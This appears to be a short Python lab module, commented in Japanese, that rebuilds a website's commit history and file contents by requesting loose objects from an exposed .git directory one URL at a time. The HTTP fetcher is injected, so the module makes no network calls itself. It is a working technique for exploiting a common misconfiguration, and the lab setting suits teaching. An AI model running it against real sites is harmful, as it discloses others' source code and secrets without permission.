"""サイトを見に来た人のまね。URL を 1 つずつ頼むだけで、.git の中の記録をたどる（通信はしない）。

フォルダの一覧は見られなくても、.git の中は名前の決まりが分かっているので、次に頼む URL が順に分かる。
（git がまとめて圧縮した pack ファイルは、この Lab では扱わない。）
"""
import zlib


def recover(get) -> dict:
    """get(path) → (status, body)。頼んだ URL と、取り出せた記録（新しい順）を返す。"""
    requests = []

    def ask(path):
        status, body = get(path)
        requests.append({"path": path, "status": status})
        return body if status == 200 else None

    def obj(sha):
        raw = ask(f"/.git/objects/{sha[:2]}/{sha[2:]}")
        return zlib.decompress(raw).split(b"\0", 1)[1] if raw else None

    commits = []
    head = ask("/.git/HEAD")  # ref: refs/heads/main
    ref = head and ask("/.git/" + head.decode().removeprefix("ref: ").strip())
    sha = ref.decode().strip() if ref else None
    while sha and (commit := obj(sha)):
        top, message = commit.decode().split("\n\n", 1)
        fields = dict(line.split(" ", 1) for line in top.splitlines())
        tree, files = obj(fields["tree"]) or b"", {}
        while tree:  # 「種類 名前\0番号 20 バイト」の繰り返し
            name, rest = tree.split(b"\0", 1)
            files[name.split(b" ")[1].decode()] = (obj(rest[:20].hex()) or b"").decode()
            tree = rest[20:]
        commits.append({"sha": sha[:7], "message": message.strip(), "files": files})
        sha = fields.get("parent")  # 1 つ前の記録へ
    return {"requests": requests, "commits": commits}
